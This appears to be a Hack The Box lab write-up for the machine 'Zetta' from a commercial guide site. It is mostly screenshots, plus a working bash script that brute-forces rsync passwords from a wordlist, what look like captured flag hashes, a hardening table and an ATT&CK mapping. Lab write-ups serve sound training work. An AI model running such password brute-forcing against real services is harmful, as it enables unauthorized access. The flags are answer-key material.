# ⚡ SecLabs Playbook: Zetta

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Hard-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Zetta** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Zetta` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Hard |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

![step_01.png](./images/step_01.png)

![step_02.png](./images/step_02.png)

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

![step_13.png](./images/step_13.png)

![step_14.png](./images/step_14.png)

```jsx
#!/usr/bin/env bash

set -u -o pipefail   # (NO set -e para no abortar en fallos de rsync)

WL="${1:-wordlists.txt}"
USER="${2:-roy}"
HOSTPORT="${3:-[dead:beef::57a:71c:23:77a]:8730}"
MODULE="${4:-home_roy}"

URL="rsync://${USER}@${HOSTPORT}/${MODULE}/"

[ -f "$WL" ] || { echo "[-] Wordlist not found: $WL"; exit 1; }

echo "[*] Target: $URL"
echo "[*] Wordlist: $WL"
echo

TIMEOUT="$(command -v timeout || true)"
tries=0

while IFS= read -r pass || [[ -n "$pass" ]]; do
  pass="${pass%$'\r'}"         # strip CR si viene de Windows
  [[ -n "$pass" ]] || continue

  tries=$((tries+1))
  if (( tries % 100 == 0 )); then echo "[i] Tried $tries passwords..."; fi

  if [ -n "$TIMEOUT" ]; then
    # Dentro de 'if' para que set -e (si existiera) no tumbe el script
    if RSYNC_PASSWORD="$pass" "$TIMEOUT" 4 rsync --no-motd --list-only "$URL" >/dev/null 2>&1; then
      echo "[+] Password found: $pass"
      exit 0
    fi
  else
    if RSYNC_PASSWORD="$pass" rsync --no-motd --list-only "$URL" >/dev/null 2>&1; then
      echo "[+] Password found: $pass"
      exit 0
    fi
  fi
done < "$WL"

echo "[-] No hit with this wordlist."
exit 2

```

3af43b0599ed4a4b52ed37186cc5b8d6

![step_15.png](./images/step_15.png)

![step_16.png](./images/step_16.png)

![step_17.png](./images/step_17.png)

![step_18.png](./images/step_18.png)

![step_19.png](./images/step_19.png)

![step_20.png](./images/step_20.png)

![step_21.png](./images/step_21.png)

60b5c87e0a0551c600a9ca76994d2737

![step_22.png](./images/step_22.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
